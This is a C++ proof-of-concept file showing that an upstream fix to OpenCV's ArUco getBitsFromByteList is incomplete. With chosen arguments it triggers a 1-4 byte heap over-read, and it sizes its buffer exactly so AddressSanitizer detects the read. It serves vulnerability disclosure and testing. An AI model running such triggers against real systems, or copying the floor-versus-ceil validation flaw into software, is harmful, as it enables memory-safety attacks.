// PoC for incomplete fix of cv::aruco::Dictionary::getBitsFromByteList
// (upstream fix commit ae6198e00, "Rewrite getBitsFromByteList to avoid harmless
// buffer overflow", 2026-04-15, merged on 5.x).
//
// The fix rewrote the bit extraction loop and bounded the reads by
//   currentBytePtrEnd = byteList.ptr() + base + bits.total()/8
// with base = rotationId * ceil(markerSize^2/8), but the function's own input
// validation (unchanged by the fix) only requires
//   byteList.total() >= markerSize*markerSize/8      (floor!)
// so a caller can pass a byteList row that is 1 byte shorter than ceil().
// For rotationId == 3 the read then runs 1..4 bytes past the end of the
// caller-provided row.
//
// The byteList is built on an exactly sized heap buffer (not cv::Mat::alloc)
// on purpose: cv::fastMalloc pads small blocks, which would hide the 1-4 byte
// overrun from ASan.  A row length of cols*4 bytes with cols = floor(n^2/8)
// passes every CV_Assert in the function.

#include <opencv2/objdetect/aruco_dictionary.hpp>

#include <cstdio>
#include <cstdlib>
#include <cstring>

int main(int argc, char** argv)
{
    if (argc < 4)
    {
        std::fprintf(stderr, "usage: %s <cols> <markerSize> <rotationId>\n", argv[0]);
        std::fprintf(stderr, "  original-bug PoC : 2 4 3   (s0 OOB read, s1 clean)\n");
        std::fprintf(stderr, "  bypass   PoC     : 3 5 3   (s1 + HEAD OOB read)\n");
        std::fprintf(stderr, "  control (clean)  : 4 5 3   (row long enough)\n");
        return 2;
    }
    const int cols = std::atoi(argv[1]);
    const int markerSize = std::atoi(argv[2]);
    const int rotationId = std::atoi(argv[3]);

    const size_t rowBytes = (size_t)cols * 4; // CV_8UC4
    unsigned char* ext = new unsigned char[rowBytes];
    for (size_t i = 0; i < rowBytes; i++)
        ext[i] = (unsigned char)(0x80u | (unsigned)(i * 37u));

    cv::Mat byteList(1, cols, CV_8UC4, ext); // external, exactly sized buffer

    std::fprintf(stderr, "[poc] cols=%d rowBytes=%zu markerSize=%d rotationId=%d "
                         "(n^2=%d, floor/8=%d, ceil/8=%d)\n",
                 cols, rowBytes, markerSize, rotationId,
                 markerSize * markerSize, markerSize * markerSize / 8,
                 (markerSize * markerSize + 7) / 8);
    std::fflush(stderr);

    cv::Mat bits = cv::aruco::Dictionary::getBitsFromByteList(byteList, markerSize, rotationId);

    std::printf("OK: bits %dx%d\n", bits.rows, bits.cols);
    delete[] ext;
    return 0;
}
